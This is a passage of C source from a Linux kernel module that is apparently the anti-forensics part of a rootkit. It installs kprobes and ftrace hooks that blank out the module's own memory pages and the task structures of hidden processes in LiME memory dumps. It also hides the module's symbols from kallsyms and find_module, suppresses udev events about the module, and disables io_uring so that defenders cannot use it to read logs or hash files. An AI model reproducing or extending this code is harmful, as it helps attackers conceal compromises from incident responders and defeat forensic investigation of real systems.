    return nch_self_range(addr, len) || sd_hidden_task_range(addr, len);
}

static notrace u64 sd_task_start_time(const struct task_struct *t)
{
#if LINUX_VERSION_CODE >= KERNEL_VERSION(3, 17, 0)
    return t->start_time;
#else
    return (u64)t->start_time.tv_sec * NSEC_PER_SEC + t->start_time.tv_nsec;
#endif
}

static notrace bool sd_owner_alive(int pid, u64 start)
{
    struct task_struct *t;
    bool alive = false;

    if (pid <= 0)
        return false;
    rcu_read_lock();
    t = pid_task(find_vpid(pid), PIDTYPE_PID);
    if (t && sd_task_start_time(t) == start)
        alive = true;
    rcu_read_unlock();
    return alive;
}

/* Called with sd_pages_lock held. Drop ranges whose owning hidden task has
 * exited (or whose pid was reused); task_struct pages are freed then and can
 * be handed to unrelated allocations, so keeping stale ranges both leaked
 * capacity and zeroed unrelated pages. */
static notrace void sd_prune_partial_locked(void)
{
    int i, w = 0;

    for (i = 0; i < sd_partial_count; i++) {
        if (sd_partial[i].owner_pid &&
            !sd_owner_alive(sd_partial[i].owner_pid,
                            sd_partial[i].owner_start))
            continue;
        if (w != i)
            sd_partial[w] = sd_partial[i];
        w++;
    }
    sd_partial_count = w;
}

notrace void sd_register_hidden_task(struct task_struct *task)
{
    unsigned long addr, end, flags;
    int owner_pid;
    u64 owner_start;

    if (!task)
        return;
    owner_pid = task->pid;
    owner_start = sd_task_start_time(task);

    spin_lock_irqsave(&sd_pages_lock, flags);
    sd_prune_partial_locked();
    spin_unlock_irqrestore(&sd_pages_lock, flags);

    addr = (unsigned long)task & PAGE_MASK;
    end  = (unsigned long)task + sizeof(*task);
    spin_lock_irqsave(&sd_pages_lock, flags);
    sd_add_task_va_locked((unsigned long)task, end);
    spin_unlock_irqrestore(&sd_pages_lock, flags);
    while (addr < end) {
        unsigned long pg_end = addr + PAGE_SIZE;
        unsigned long off    = ((unsigned long)task > addr)
                               ? ((unsigned long)task - addr) : 0;
        unsigned long len    = min(pg_end, end) - (addr + off);
        unsigned long phys   = sd_va_phys((void *)addr);
        int i;

        if (phys) {
            spin_lock_irqsave(&sd_pages_lock, flags);
            for (i = 0; i < sd_partial_count; i++) {
                if (sd_partial[i].phys == phys &&
                    sd_partial[i].off == off) {
                    if (len > sd_partial[i].len)
                        sd_partial[i].len = len;
                    goto next;
                }
            }
            if (sd_partial_count < SD_MAX_PARTIAL) {
                sd_partial[sd_partial_count].phys        = phys;
                sd_partial[sd_partial_count].off         = off;
                sd_partial[sd_partial_count].len         = len;
                sd_partial[sd_partial_count].owner_pid   = owner_pid;
                sd_partial[sd_partial_count].owner_start = owner_start;
                sd_partial_count++;
            }
next:
            spin_unlock_irqrestore(&sd_pages_lock, flags);
        }
        addr += PAGE_SIZE;
    }
}

/* Resolve a read source page: full module page -> sd_zero_page; registered
 * partial range -> redacted pool page (slot stored for kretprobe release). */
static notrace const void *sd_redact_read_page(const void *src, size_t len,
                                               int *slot)
{
    unsigned long off = (unsigned long)src & ~PAGE_MASK;
    unsigned long n = PAGE_SIZE - off;
    unsigned long phys, flags;
    int i;
    const void *out = NULL;
    char *scratch = NULL;

    *slot = -1;
    if (!len || len > n)
        return NULL; /* cannot represent a multi-page copy in one scratch page */
    if (!sd_mod_phys_count && !sd_partial_count)
        return NULL;
    if (!src)
        return NULL;
    phys = sd_va_phys(src);
    if (!phys)
        return NULL;
    if (sd_is_mod_page(phys))
        return sd_zero_page + off;
    if (!sd_partial_count)
        return NULL;

    spin_lock_irqsave(&sd_pages_lock, flags);
    for (i = 0; i < sd_partial_count; i++) {
        if (sd_partial[i].phys != phys)
            continue;
        if (!scratch) {
            int s = sd_pool_alloc();
            if (s < 0) {
                out = sd_zero_page + off;
                break;
            }
            scratch = sd_wpool[s];
            *slot = s;
            memset(scratch, 0, off);
            memcpy(scratch + off, src, n);
        }
        if (sd_partial[i].off >= PAGE_SIZE ||
            sd_partial[i].len > PAGE_SIZE - sd_partial[i].off)
            continue;
        memset(scratch + sd_partial[i].off, 0, sd_partial[i].len);
    }
    if (scratch)
        out = scratch + off;
    spin_unlock_irqrestore(&sd_pages_lock, flags);
    return out;
}

/* Write-sink variant (kernel_write/vfs_write/kernel_sendmsg). A chunk that
 * fits in one page keeps the fast single-page pool path; a chunk crossing a
 * page boundary uses a contiguous multi-page scratch slot so every source
 * page is checked and partial ranges on later pages are redacted too. */
static notrace const void *sd_redact_src_multi(const void *buf, size_t count,
                                               int *slot)
{
    unsigned long base = (unsigned long)buf & PAGE_MASK;
    unsigned long off = (unsigned long)buf & ~PAGE_MASK;
    size_t pages = (off + count + PAGE_SIZE - 1) >> PAGE_SHIFT;
    unsigned long flags;
    char *scratch;
    bool hidden = false;
    int s, p, i;

    if (pages > SD_WPOOL_WRITE_PAGES)
        return NULL;

    spin_lock_irqsave(&sd_pages_lock, flags);
    for (p = 0; p < (int)pages; p++) {
        unsigned long phys = sd_va_phys((void *)(base +
                                                 (unsigned long)p * PAGE_SIZE));

        if (!phys)
            continue;
        if (sd_is_mod_page(phys)) {
            hidden = true;
            break;
        }
        for (i = 0; i < sd_partial_count; i++) {
            if (sd_partial[i].phys == phys) {
                hidden = true;
                break;
            }
        }
        if (hidden)
            break;
    }
    spin_unlock_irqrestore(&sd_pages_lock, flags);
    if (!hidden)
        return NULL;

    s = sd_wpool_write_alloc();
    if (s < 0)
        return NULL;
    scratch = sd_wpool_write[s];
    memset(scratch, 0, pages * PAGE_SIZE);

    spin_lock_irqsave(&sd_pages_lock, flags);
    for (p = 0; p < (int)pages; p++) {
        unsigned long page_va = base + (unsigned long)p * PAGE_SIZE;
        unsigned long phys = sd_va_phys((void *)page_va);
        size_t start = (p == 0) ? off : 0;
        size_t end = off + count - (size_t)p * PAGE_SIZE;
        size_t len;
        bool mod_page = phys && sd_is_mod_page(phys);

        if (end > PAGE_SIZE)
            end = PAGE_SIZE;
        if (start >= end)
            continue;
        len = end - start;
        if (!mod_page)
            memcpy(scratch + (size_t)p * PAGE_SIZE + start,
                   (const void *)(page_va + start), len);
        if (!phys)
            continue;
        for (i = 0; i < sd_partial_count; i++) {
            size_t zstart, zend;

            if (sd_partial[i].phys != phys)
                continue;
            zstart = sd_partial[i].off;
            zend = sd_partial[i].off + sd_partial[i].len;
            if (zend > PAGE_SIZE)
                zend = PAGE_SIZE;
            if (zstart < PAGE_SIZE && zend > zstart)
                memset(scratch + (size_t)p * PAGE_SIZE + zstart, 0,
                       zend - zstart);
        }
    }
    spin_unlock_irqrestore(&sd_pages_lock, flags);
    *slot = SD_WRITE_SLOT_BASE + s;
    return scratch + off;
}

static notrace const void *sd_redact_src(const void *buf, size_t count, int *slot)
{
    unsigned long off, phys, flags;
    int i;
    const void *out = NULL;
    char *scratch = NULL;

    *slot = -1;
    if (!sd_mod_phys_count && !sd_partial_count)
        return NULL;
    if (!buf || !count)
        return NULL;
    off = (unsigned long)buf & ~PAGE_MASK;
    if (count > PAGE_SIZE - off)
        return sd_redact_src_multi(buf, count, slot);
    phys = sd_va_phys(buf);
    if (!phys)
        return NULL;
    if (sd_is_mod_page(phys))
        return sd_zero_page + off;
    if (!sd_partial_count)
        return NULL;

    spin_lock_irqsave(&sd_pages_lock, flags);
    for (i = 0; i < sd_partial_count; i++) {
        if (sd_partial[i].phys != phys)
            continue;
        if (!scratch) {
            int s = sd_pool_alloc();
            if (s < 0) {
                out = sd_zero_page + off;
                break;
            }
            scratch = sd_wpool[s];
            *slot = s;
            memset(scratch, 0, off);
            memcpy(scratch + off, buf, PAGE_SIZE - off);
        }
        if (sd_partial[i].off >= PAGE_SIZE ||
            sd_partial[i].len > PAGE_SIZE - sd_partial[i].off)
            continue;
        memset(scratch + sd_partial[i].off, 0, sd_partial[i].len);
    }
    if (scratch)
        out = scratch + off;
    spin_unlock_irqrestore(&sd_pages_lock, flags);
    return out;
}

static int notrace sd_pool_rp_ret(struct kretprobe_instance *ri,
                                  struct pt_regs *regs)
{
    if (ri->data)
        sd_pool_release(*(int *)ri->data);
    return 0;
}

static int notrace sd_read_rp_entry(struct kretprobe_instance *ri,
                                    struct pt_regs *regs)
{
    int slot = -1;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5, 8, 0)
    size_t len = (unsigned int)regs->dx; /* copy_mc_to_kernel(dst, src, len) */
#else
    size_t len = PAGE_SIZE;              /* copy_page(to, from) */
#endif
    const void *out = sd_redact_read_page((const void *)regs->si, len, &slot);

    if (out)
        regs->si = (unsigned long)out;
    *(int *)ri->data = slot;
    return 0;
}

/* Precise self-write predicate: does ret_ip execute from THIS module?
 * Checks our own memory map rather than nch_self(), and counts init-class
 * sections only while the module is still coming up. Once MODULE_STATE_LIVE
 * the kernel has freed init sections and module_alloc() can reuse both
 * their VA and physical pages for an unrelated module; a stale range must
 * not classify that module's write as ours (nor make copy_mc zero its
 * pages). */
static notrace bool sd_self_text(unsigned long addr)
{
#if defined(NCH_HAVE_MOD_MEM)
    enum mod_mem_type s;
    bool live = (READ_ONCE(THIS_MODULE->state) == MODULE_STATE_LIVE);

    for (s = 0; s < MOD_MEM_NUM_TYPES; s++) {
        unsigned long b, z;

        if (live && mod_mem_type_is_init(s))
            continue;
        b = (unsigned long)THIS_MODULE->mem[s].base;
        z = (unsigned long)THIS_MODULE->mem[s].size;
        if (b && z && addr >= b && addr < b + z)
            return true;
    }
    return false;
#else
    return nch_self(addr);
#endif
}

/* The module itself writes loader_blob (module .rodata, a registered module
 * page) through nch_kernel_write/nch_portable; those calls must pass through
 * untouched. At kprobe entry the caller's return address is the word at
 * regs->sp; a return address inside our own text range is a self-write. */
static notrace bool sd_caller_is_self(struct pt_regs *regs)
{
    unsigned long ret_ip = 0;

    if (regs && regs->sp)
        ret_ip = READ_ONCE(*(unsigned long *)regs->sp);
    return sd_self_text(ret_ip);
}

static int notrace sd_kernel_write_rp_entry(struct kretprobe_instance *ri,
                                            struct pt_regs *regs)
{
    int slot = -1;

    if (!sd_caller_is_self(regs)) {
        const void *src = sd_redact_src((const void *)regs->si,
                                        (size_t)regs->dx, &slot);
        if (src)
            regs->si = (unsigned long)src;
    }
    *(int *)ri->data = slot;
    return 0;
}

static int notrace sd_vfs_write_rp_entry(struct kretprobe_instance *ri,
                                         struct pt_regs *regs)
{
    int slot = -1;

#if LINUX_VERSION_CODE < KERNEL_VERSION(5, 10, 0)
    /* Normal user writes pass a user pointer and USER_DS; only the old
     * set_fs(KERNEL_DS) kernel-writer pattern (LiME 1.7.5 disk method) can
     * hand vfs_write a direct-map kernel pointer. */
    if (!segment_eq(get_fs(), KERNEL_DS)) {
        *(int *)ri->data = -1;
        return 0;
    }
#endif
    if (!sd_caller_is_self(regs)) {
        const void *src = sd_redact_src((const void *)regs->si,
                                        (size_t)regs->dx, &slot);
        if (src)
            regs->si = (unsigned long)src;
    }
    *(int *)ri->data = slot;
    return 0;
}

/* kernel_sendmsg(sock, msg, vec, num, size): a normal C function, so the
 * args are di, si, dx, cx (NOT the syscall ABI r10). LiME sends one kvec
 * pointing at the mapped page. */
static int notrace sd_sendmsg_rp_entry(struct kretprobe_instance *ri,
                                       struct pt_regs *regs)
{
    struct kvec *vec = (struct kvec *)regs->dx;
    size_t num = (size_t)regs->cx;
    int slot = -1;

    if ((sd_mod_phys_count || sd_partial_count) && num == 1 && vec &&
        !sd_caller_is_self(regs)) {
        const void *src = sd_redact_src(vec->iov_base, vec->iov_len, &slot);
        if (src)
            vec->iov_base = (void *)src;
    }
    *(int *)ri->data = slot;
    return 0;
}

static int sd_rp_install_one(struct kretprobe *rp, const char *sym,
                             kretprobe_handler_t entry)
{
    unsigned long addr = (unsigned long)resolve_sym(sym);
    int ret;

    if (!addr)
        return -ENOENT;
    sd_protect_addr_named(addr, sym);
    memset(rp, 0, sizeof(*rp));
    rp->kp.addr        = (kprobe_opcode_t *)addr;
    rp->entry_handler  = entry;
    rp->handler        = sd_pool_rp_ret;
    rp->data_size      = sizeof(int);
    rp->maxactive      = 512;
    ret = register_kretprobe(rp);
    return ret;
}

static struct kretprobe sd_copy_mc_rp;
static int sd_copy_mc_rp_active = 0;

static int sd_copy_mc_kprobe_install(void)
{
    int ret = sd_rp_install_one(&sd_copy_mc_rp, "copy_mc_to_kernel",
                                sd_read_rp_entry);

    if (ret == 0)
        sd_copy_mc_rp_active = 1;
    return ret;
}

static void sd_copy_mc_kprobe_remove(void)
{
    if (sd_copy_mc_rp_active) {
        unregister_kretprobe(&sd_copy_mc_rp);
        sd_copy_mc_rp_active = 0;
    }
}

/* LiME before 5.8 reads each RAM page with copy_page(vpage, page_address(p))
 * (LiME src/main.c #else branch). copy_page(to, from): regs->si = from.
 * Same redaction contract as copy_mc_to_kernel: full module page ->
 * sd_zero_page, registered partial range -> redacted pool copy. */
static struct kretprobe sd_copy_page_rp;
static int sd_copy_page_rp_active = 0;

static int sd_copy_page_kprobe_install(void)
{
    int ret = sd_rp_install_one(&sd_copy_page_rp, "copy_page",
                                sd_read_rp_entry);

    if (ret == 0)
        sd_copy_page_rp_active = 1;
    return ret;
}

static void sd_copy_page_kprobe_remove(void)
{
    if (sd_copy_page_rp_active) {
        unregister_kretprobe(&sd_copy_page_rp);
        sd_copy_page_rp_active = 0;
    }
}

static struct kretprobe sd_write_rp[3];
static int sd_write_rp_active[3];

static void sd_write_rp_install_one(int idx, const char *sym,
                                    kretprobe_handler_t entry)
{
    if (sd_rp_install_one(&sd_write_rp[idx], sym, entry) == 0)
        sd_write_rp_active[idx] = 1;
}

static void sd_lime_write_install(void)
{
    sd_write_rp_install_one(0, "kernel_write", sd_kernel_write_rp_entry);
#if LINUX_VERSION_CODE < KERNEL_VERSION(5, 10, 0)
    sd_write_rp_install_one(1, "vfs_write", sd_vfs_write_rp_entry);
#endif
    sd_write_rp_install_one(2, "kernel_sendmsg", sd_sendmsg_rp_entry);
}

static void sd_lime_write_remove(void)
{
    int i;

    for (i = 0; i < 3; i++) {
        if (sd_write_rp_active[i]) {
            unregister_kretprobe(&sd_write_rp[i]);
            sd_write_rp_active[i] = 0;
        }
    }
}

/* v8.12 (SD-8): suppress kobject_uevent_env for our module kobject so
 * udevadm never sees the KOBJ_ADD / KOBJ_REMOVE events that
 * do_init_module / kobject_del fire during the 20-ms hide window. */
struct kobject *nch_mod_kobj = NULL;
/* Adopted stage-1 seed kobject: suppress its KOBJ_REMOVE while hiding it. */
struct kobject *nch_foreign_kobj = NULL;

static int (*orig_kobject_uevent_env)(struct kobject *kobj,
                                      enum kobject_action action,
                                      char *envp_ext[]);

static notrace int hook_kobject_uevent_env(struct kobject *kobj,
                                           enum kobject_action action,
                                           char *envp_ext[])
{
    if (kobj && ((nch_mod_kobj && kobj == nch_mod_kobj) ||
                 (nch_foreign_kobj && kobj == nch_foreign_kobj)))
        return 0; /* suppress add/remove for our/seed module kobject */
    return orig_kobject_uevent_env(kobj, action, envp_ext);
}

/* io_uring bypasses every ftrace syscall hook: an SQE read/write runs
 * through ->read_iter/->write_iter, never __x64_sys_read/write. That would
 * let a defender clear/read kmsg and hash our files without hitting the
 * antiforensics and printk-substitution hooks. Refuse io_uring while armed;
 * the unlock token restores it for operator cleanup.
 *
 * 6.8 exposes no traceable __x64_sys_io_uring_setup wrapper (only the body
 * is in the ftrace list), so this hooks the body and therefore receives the
 * real arguments (entries, params) — NOT a pt_regs pointer. Do not treat the
 * first argument as regs here. */
static asmlinkage long (*orig_io_uring_setup)(const struct pt_regs *);

static notrace long hook_io_uring_setup(unsigned int entries, void *params)
{
    if (!nch_unlock_active())
        return -ENOSYS;
    return ((long (*)(unsigned int, void *))orig_io_uring_setup)(entries, params);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook sd_hooks_core[] = {
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,8,0)
    HOOK("copy_from_kernel_nofault", hook_copy_from_kernel_nofault,
                                     &orig_copy_from_kernel_nofault),
#else
    /* <5.8: symbol is probe_kernel_read (same dst/src/size signature) */
    HOOK("probe_kernel_read", hook_copy_from_kernel_nofault,
                              &orig_copy_from_kernel_nofault),
#endif
    HOOK("kallsyms_lookup",          hook_kallsyms_lookup,
                                     &orig_kallsyms_lookup),
    HOOK("kallsyms_on_each_symbol",  hook_kallsyms_on_each_symbol,
                                     &orig_kallsyms_on_each_symbol),
    HOOK("__module_address",         hook_module_address,
                                     &orig_module_address),
    HOOK("find_module",              hook_find_module,
                                     &orig_find_module),
    HOOK("kobject_uevent_env",       hook_kobject_uevent_env,
                                     &orig_kobject_uevent_env),
    /* 6.8 has no traceable __x64_sys_io_uring_setup wrapper: only the
     * io_uring_setup body and the ia32 wrapper are in the ftrace list. */
    HOOK("io_uring_setup",            hook_io_uring_setup,
                                     &orig_io_uring_setup),
};
#else
/* v8.8 (SD-3): <4.17 kprobe/kretprobe backend for sd_hooks_core.
 *
 * On <4.17 ftrace IPMODIFY is unavailable. We implement the two most
 * important coverage points as direct kretprobes (registered by addr,
 * not symbol_name — FT-F3 fix):
 *   1. kallsyms_lookup_name: if return value is in our module range,
 *      replace with 0 → callers find nothing at our function addresses.
 *   2. __module_address: same check → find_module(our_addr) returns NULL.
 *
 * No entry_handler needed (no input state to save).
 * Uses regs_return_value/regs_set_return_value for portability.
 */
static struct kretprobe sd_kret_kallsyms;
static struct kretprobe sd_kret_module_addr;
static int sd_kret_kallsyms_active = 0;
static int sd_kret_module_addr_active = 0;

static int sd_kallsyms_ret_handler(struct kretprobe_instance *ri,
                                    struct pt_regs *regs)
{
    /* regs_return_value/regs_set_return_value absent on 3.10/4.4 */
    unsigned long ret = regs->ax;
    if (ret && nch_self(ret))
        regs->ax = 0;
    return 0;
}

static int sd_module_addr_ret_handler(struct kretprobe_instance *ri,
                                       struct pt_regs *regs)
{
    unsigned long ret = regs->ax;
    if (ret && nch_self(ret))
        regs->ax = 0;
    return 0;
}

static void sd_kret_install_one(struct kretprobe *kr, const char *sym,
                                 kretprobe_handler_t ret_fn, int *active)
{
    unsigned long addr = (unsigned long)resolve_sym(sym);
    if (!addr)
        return;
    sd_protect_addr_named(addr, sym);
    memset(kr, 0, sizeof(*kr));
    kr->kp.addr        = (kprobe_opcode_t *)addr;
    kr->kp.post_handler = NULL;   /* mandatory OPTPROBES suppressor via kretprobe */
    kr->handler        = ret_fn;
    kr->maxactive      = 8;
    if (register_kretprobe(kr) == 0)
        *active = 1;
}

static void sd_kret_remove_one(struct kretprobe *kr, int *active)
{
    if (*active) {
        unregister_kretprobe(kr);
        *active = 0;
    }
}

static struct ftrace_hook sd_hooks_core[0];
#endif

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook sd_hooks_lime[] = {
    HOOK("walk_system_ram_res",  hook_walk_system_ram_res,  &orig_walk_system_ram_res),
    HOOK("walk_iomem_res_desc",  hook_walk_iomem_res_desc,  &orig_walk_iomem_res_desc),
};
#else
/* <4.17: ftrace-style bodies — gated empty until per-hook
 * conversion (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook sd_hooks_lime[0];
#endif

static unsigned int sd_lime_installed = 0;

notrace int selfdefense_init(void)
{
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    /* v8.8 (SD-3): install kretprobes for kallsyms_lookup_name and
     * __module_address so callers can't resolve our hooked symbol
     * nch_rng_lo/hi are set by sd_init_self_range() in main.c before this runs. */
    sd_kret_install_one(&sd_kret_kallsyms, "kallsyms_lookup_name",
                        sd_kallsyms_ret_handler, &sd_kret_kallsyms_active);
    sd_kret_install_one(&sd_kret_module_addr, "__module_address",
                        sd_module_addr_ret_handler, &sd_kret_module_addr_active);
    /* LiME physical-page interception on the kprobe tier: our pages must be
     * known to sd_is_mod_page and copy_page must be hooked (copy_mc_to_kernel
     * does not exist before 5.8, so LiME <5.8 uses copy_page). */
    sd_init_mod_pages();
    sd_copy_page_kprobe_install();
    sd_lime_write_install();
    return 0;
#else
    int err;

    /* nch_self range is set by sd_init_self_range() in module init */


    /* v8.6 (F1/SD-2): NULL-safe — if resolution fails the hook keeps
     * snapshot semantics (pre-v8.6 behavior). */
    sd_text_mutex = (struct mutex *)resolve_sym("text_mutex");
    sd_init_mod_pages();

#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    /* kprobe backend: sd_hooks_* tables are gated empty (P6) — the
     * <5.8 `&sd_hooks_core[1], ARRAY_SIZE()-1` arithmetic underflows
     * to SIZE_MAX on a 0-entry table (live-verified: NULL strcmp oops
     * in fh_install_hook from selfdefense_init). Install nothing. */
    err = 0;
#elif LINUX_VERSION_CODE >= KERNEL_VERSION(5,8,0)
    /* Optional install — kobject_uevent_env may fail on 6.8+.
     * Ignore return value: individual hook failures are non-fatal;
     * the core snapshot/filter hooks that DO install still function. */
    fh_install_hooks_optional(sd_hooks_core, ARRAY_SIZE(sd_hooks_core));
    err = 0;
#else
    fh_install_hooks_optional(&sd_hooks_core[1], ARRAY_SIZE(sd_hooks_core) - 1);
    err = 0;
#endif

    {
        int i;
        for (i = 0; i < (int)ARRAY_SIZE(sd_hooks_lime); i++) {
            if (fh_install_hook(&sd_hooks_lime[i]) == 0)
                sd_lime_installed |= (1u << i);
        }
    }

    sd_copy_mc_kprobe_install();
#if LINUX_VERSION_CODE < KERNEL_VERSION(5,8,0)
    /* LiME <5.8 uses copy_page (no copy_mc_to_kernel yet). */
    sd_copy_page_kprobe_install();
#endif
    sd_lime_write_install();

    return 0;
#endif
}

notrace void selfdefense_exit(void)
{
    sd_copy_mc_kprobe_remove();
    sd_copy_page_kprobe_remove();
    sd_lime_write_remove();
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    sd_kret_remove_one(&sd_kret_kallsyms, &sd_kret_kallsyms_active);
    sd_kret_remove_one(&sd_kret_module_addr, &sd_kret_module_addr_active);
#endif
    fh_remove_hooks(sd_hooks_core, ARRAY_SIZE(sd_hooks_core));

    {
        int i;
        for (i = 0; i < (int)ARRAY_SIZE(sd_hooks_lime); i++) {
            if (sd_lime_installed & (1u << i))
                fh_remove_hook(&sd_hooks_lime[i]);
        }
        sd_lime_installed = 0;
    }
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    sd_bootstrap_kprobe_unhook();
#endif

    nsnaps = 0;
}